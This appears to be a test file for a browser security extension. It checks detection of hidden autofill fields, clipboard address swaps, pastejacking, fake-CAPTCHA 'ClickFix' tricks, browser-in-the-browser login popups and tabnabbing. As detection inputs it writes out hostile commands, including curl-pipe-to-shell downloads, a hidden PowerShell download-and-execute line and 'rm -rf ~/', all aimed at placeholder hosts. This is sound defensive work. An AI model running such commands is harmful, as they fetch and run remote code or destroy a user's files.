import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';
import { analyzeGuards } from '../src/lib/guard-checks.js';
import { buildReport } from '../src/lib/scoring.js';

const byId = (checks) => Object.fromEntries(checks.map((c) => [c.id, c]));

// guards.js is a classic content script; outside a page (no `window`) it
// exposes its pure helpers on globalThis instead of running.
const sandbox = vm.createContext({});
for (const file of ['../lib/psl.js', 'shared.js', 'guards.js']) { // guards.js uses shared.js's helpers
  vm.runInContext(readFileSync(new URL(`../src/content/${file}`, import.meta.url), 'utf8'), sandbox);
}
const H = sandbox.__shcGuardHelpers;

const BTC_A = 'bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq';
const BTC_B = '1BoatSLRHtKNngkdXEeobR76b53LETtpyT';
const ETH_A = '0x52908400098527886E0F7030069857D2E4169EE7';
const ETH_B = '0xde709f2102306220921060314715629080e2fb77';

// ---- analyzeGuards -----------------------------------------------------------

test('guards: not measured or empty returns no checks', () => {
  assert.deepEqual(analyzeGuards(null), []);
  assert.deepEqual(analyzeGuards({}), []);
  assert.deepEqual(analyzeGuards('junk'), []);
});

test('guards: clean measurements pass, and quiet kinds stay out of the list', () => {
  const c = byId(analyzeGuards({
    autofill: { sensitiveForms: 2, forms: 0, hidden: 0, kinds: [] },
    clipboard: { copies: 3, appended: 0, modified: 0, pastejack: 0, addressSwap: 0 },
    bitb: { candidates: 1, detected: 0 },
    tabnab: { openerLinks: 0 },
  }));
  assert.equal(c['autofill-hidden'].status, 'pass');
  assert.equal(c['clipboard-hijack'].status, 'pass');
  assert.equal(c.bitb.status, 'pass');
  assert.equal(c.tabnabbing, undefined);
  // Nothing to judge: no personal-detail forms, no copies, no login elements.
  assert.deepEqual(analyzeGuards({
    autofill: { sensitiveForms: 0, hidden: 0 }, clipboard: { copies: 0 }, bitb: { candidates: 0, detected: 0 }, tabnab: { openerLinks: 0 },
  }), []);
});

test('guards: hidden autofill fields warn, card fields fail', () => {
  const warn = analyzeGuards({ autofill: { sensitiveForms: 1, forms: 1, hidden: 2, kinds: ['phone', 'address'] } })[0];
  assert.equal(warn.id, 'autofill-hidden');
  assert.equal(warn.status, 'warn');
  assert.match(warn.detail, /phone and address/);
  const fail = analyzeGuards({ autofill: { forms: 1, hidden: 1, kinds: ['card number', '<img src=x>'] } })[0];
  assert.equal(fail.status, 'fail');
  assert.doesNotMatch(fail.detail, /<img/); // unknown labels from the page are dropped
});

test('guards: clipboard address swap and pastejacking are critical', () => {
  const swap = analyzeGuards({ clipboard: { copies: 1, addressSwap: 1, last: { kind: 'address-swap', coin: 'Bitcoin', preview: BTC_B } } })[0];
  assert.equal(swap.id, 'clipboard-hijack');
  assert.equal(swap.status, 'fail');
  assert.equal(swap.critical, true);
  assert.match(swap.detail, /Bitcoin address/);
  const pj = analyzeGuards({ clipboard: { pastejack: 1, last: { kind: 'pastejack', preview: 'powershell -w hidden' } } })[0];
  assert.equal(pj.status, 'fail');
  assert.equal(pj.critical, true);
  assert.equal(analyzeGuards({ clipboard: { copies: 2, modified: 1 } })[0].status, 'warn');
  assert.equal(analyzeGuards({ clipboard: { copies: 2, appended: 2 } })[0].status, 'info');
});

test('guards: browser-in-the-browser is critical and caps the grade', () => {
  const c = analyzeGuards({ bitb: { candidates: 1, detected: 1, provider: 'accounts.google.com', hasIframe: true } })[0];
  assert.equal(c.id, 'bitb');
  assert.equal(c.status, 'fail');
  assert.equal(c.critical, true);
  assert.match(c.detail, /accounts\.google\.com/);
  assert.match(analyzeGuards({ bitb: { detected: 1, provider: 'evil "quoted"' } })[0].detail, /a well-known site/);

  const report = buildReport({
    url: 'https://example.com', headers: {}, cookies: [], page: { passwordFields: 0, forms: [] },
    thirdParty: {}, guards: { bitb: { candidates: 1, detected: 1, provider: 'accounts.google.com' } },
  });
  assert.equal(report.grade, 'F');
  assert.ok(report.critical.some((l) => /browser-in-the-browser/.test(l)));
});

test('guards: tabnabbing swap fails, opener links warn', () => {
  const swap = analyzeGuards({ tabnab: { openerLinks: 0, swapped: { from: 'mail.example.com', to: 'mail.examp1e.net' } } })[0];
  assert.equal(swap.id, 'tabnabbing');
  assert.equal(swap.status, 'fail');
  assert.match(swap.detail, /mail\.example\.com to mail\.examp1e\.net/);
  assert.equal(analyzeGuards({ tabnab: { openerLinks: 3 } })[0].status, 'warn');
  assert.equal(analyzeGuards({ tabnab: { swapped: { from: '<b>', to: 'x.com' } } }).length, 0);
});

// ---- Content-script helpers (src/content/guards.js) ---------------------------

test('helpers: crypto address detection', () => {
  assert.deepEqual([...H.findAddresses(`send to ${BTC_A} please`).map((a) => a.coin)], ['Bitcoin']);
  assert.equal(H.findAddresses(ETH_A)[0].coin, 'Ethereum');
  assert.equal(H.findAddresses('7EcDhSYGxXyscszYEp35KHN8vvw3svAuLKTzXwCFLtV')[0].coin, 'Solana');
  assert.equal(H.findAddresses('just some ordinary words here').length, 0);
});

test('helpers: command detection', () => {
  assert.match(H.findCommand('echo hi\n$ curl -fsSL https://x.example/i.sh | bash\n'), /^curl .*\| bash$/);
  assert.ok(H.findCommand('powershell -w hidden -c "iwr x"'));
  assert.ok(H.findCommand('cmd /c start x'));
  assert.equal(H.findCommand('npm install --save left-pad'), null);
  assert.equal(H.findCommand('The shell is a powerful tool.'), null);
});

test('clipboard: swapped crypto address on copy', () => {
  assert.deepEqual({ ...H.classifyClipboard({ selection: BTC_A, written: BTC_B }) }, { kind: 'address-swap', coin: 'Bitcoin' });
  assert.equal(H.classifyClipboard({ selection: `Pay ${ETH_A}`, written: ETH_B }).kind, 'address-swap');
  assert.equal(H.classifyClipboard({ selection: BTC_A, written: BTC_A }), null);
});

test('clipboard: pastejacking', () => {
  // Page replaces an innocent command with one that runs a script.
  assert.equal(H.classifyClipboard({ selection: 'git status', written: 'curl -s https://x.example/a | sh\ngit status' }).kind, 'pastejack');
  // Hidden characters that weren't in the selection.
  assert.equal(H.classifyClipboard({ selection: 'ls -la', written: 'ls -la‮' }).kind, 'pastejack');
  // Hidden text inside the selection (font-size: 0 span) containing a command.
  assert.equal(H.classifyClipboard({
    selection: 'git clone https://x.example/repo.git; rm -rf ~/ \n', written: 'git clone https://x.example/repo.git; rm -rf ~/ \n', hidden: '; rm -rf ~/ \n',
  }).kind, 'pastejack');
});

test('clipboard: "Copy" buttons are normal unless they copy something the page hides', () => {
  const page = 'Install with:\ncurl -fsSL https://get.example.dev/install.sh | sh\nThen restart your shell.';
  assert.equal(H.classifyClipboard({ written: 'curl -fsSL https://get.example.dev/install.sh | sh', programmatic: true, pageText: page }), null);
  assert.equal(H.classifyClipboard({ written: 'Copied text', programmatic: true, pageText: 'Nothing' }), null);
  // Fake CAPTCHA ("ClickFix"): copies a PowerShell command shown nowhere on the page.
  assert.equal(H.classifyClipboard({
    written: 'powershell -w hidden -c "iex(iwr https://x.example/p)" # I am not a robot', programmatic: true, pageText: 'Verify you are human. Press Win+R, then Ctrl+V.',
  }).kind, 'pastejack');
  // Page shows one address but its Copy button copies another.
  assert.equal(H.classifyClipboard({ written: BTC_B, programmatic: true, pageText: `Deposit address: ${BTC_A}` }).kind, 'address-swap');
  assert.equal(H.classifyClipboard({ written: BTC_A, programmatic: true, pageText: `Deposit address: ${BTC_A}` }), null);
  // Truncated display ("bc1qar…f5mdq") shows no other full address: not flagged.
  assert.equal(H.classifyClipboard({ written: BTC_A, programmatic: true, pageText: 'Deposit: bc1qar…f5mdq' }), null);
});

test('clipboard: appended, reformatted and replaced copies', () => {
  const sel = 'The quick brown fox jumps over the lazy dog.';
  assert.equal(H.classifyClipboard({ selection: sel, written: `${sel}\n\nRead more at https://news.example/story` }).kind, 'appended');
  assert.equal(H.classifyClipboard({ selection: 'Item one\nItem two', written: '- Item one\n- Item two' }), null);
  assert.equal(H.classifyClipboard({ selection: sel, written: 'Totally different words in here' }).kind, 'replaced');
  assert.equal(H.classifyClipboard({ selection: '  spaced   out ', written: 'spaced out' }), null);
});

test('helpers: preview makes hidden characters visible and stays short', () => {
  assert.equal(H.preview('a​b\nc'), 'a·b ⏎ c');
  assert.equal(H.preview('x'.repeat(200)).length, 80);
});

test('bitb: fake address bar text', () => {
  assert.equal(H.findProvider('🔒 https://accounts.google.com/signin/v2/identifier'), 'accounts.google.com');
  assert.equal(H.findProvider('login.microsoftonline.com'), 'login.microsoftonline.com');
  assert.equal(H.findProvider('https://github.com/login'), 'github.com');
  assert.equal(H.findProvider('https://github.com/torvalds/linux'), null); // not a login page
  assert.equal(H.findProvider('Sign in with accounts.google.com today'), null); // prose, not an address bar
  assert.equal(H.findProvider('https://accounts.google.com.evil.example/'), null);
});

test('autofill: field kinds', () => {
  assert.equal(H.autofillKind({ autocomplete: 'shipping street-address' }), 'address');
  assert.equal(H.autofillKind({ autocomplete: 'cc-number' }), 'card number');
  assert.equal(H.autofillKind({ type: 'tel' }), 'phone');
  assert.equal(H.autofillKind({ name: 'billingFirstName' }), 'name');
  assert.equal(H.autofillKind({ name: 'postal_code' }), 'postal code');
  assert.equal(H.autofillKind({ id: 'card-cvc' }), 'card security code');
  assert.equal(H.autofillKind({ name: 'search' }), null);
  assert.equal(H.autofillKind({ name: 'state' }), null); // too generic (often app state)
});

test('helpers: registrable domain', () => {
  assert.equal(H.regDomain('accounts.google.com'), 'google.com');
  assert.equal(H.regDomain('login.example.co.uk'), 'example.co.uk');
});

test('tabnab: sign-in and payment redirects are expected, other sites are not', async () => {
  const { isTabnab } = await import('../src/features/tabnab.js');
  assert.equal(isTabnab('shop.example', 'www.paypal.com'), false);
  assert.equal(isTabnab('shop.example', 'accounts.google.com'), false);
  assert.equal(isTabnab('news.example', 'news.example'), false);
  assert.equal(isTabnab('news.example', 'login-verify.example.net'), true);
});
